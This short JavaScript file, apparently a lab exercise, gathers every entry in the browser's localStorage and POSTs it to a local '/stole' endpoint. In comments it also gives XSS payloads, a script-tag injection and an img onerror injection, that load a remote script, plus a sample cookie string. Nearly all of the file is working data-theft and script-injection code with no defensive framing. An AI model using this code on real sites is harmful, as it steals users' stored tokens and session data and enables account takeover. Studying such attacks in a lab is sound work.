// const cookies =
//   "_ga_SGGPTD0WS8=GS2.1.s1782801169$o1$g1$t1782801465$j59$l0$h0; _gcl_au=1.1.1037991917.1792070413; _ga=GA1.1.1737553759.1782801169; _ga_9P20NFKSBZ=GS2.2.s1792070413$o2$g0$t1792070413$j60$l0$h0; _ga_FXW0CZ0LE8=GS2.1.s1792072685$o3$g0$t1792072685$j60$l0$h0; _ga_XDR5FB1Z7W=GS2.1.s1796726674$o91$g1$t1796726916$j57$l0$h0";
// console.log(cookies);

const data = {};
for (let i = 0; i < localStorage.length; i++) {
  //   console.log(localStorage.getItem(localStorage.key(i)));
  data[localStorage.key(i)] = localStorage.getItem(localStorage.key(i));
}
debugger;
fetch("http://localhost:3000/stole", {
  body: JSON.stringify(data),
  method: "POST",
  headers: {
    "Content-Type": "application/json",
  },
})
  .then(async (res) => {
    if (!res.ok) {
      throw new Error(`HTTP Error: ${res.status}`);
    }

    console.log("Data received successfully");
  })
  .catch((error) => {
    console.error("Request failed:", error.message);
  });

// xss attack code
// const s = document.createElement("script");
// s.src = "http://localhost:3000/script.js";
// document.body.appendChild(s);

// Image xss attack
/*
<img
  src="invalid"
  onerror='
  const s = document.createElement("script");
  s.src = "http://localhost:3000/script.js";
  document.body.appendChild(s);
'
></img>
*/
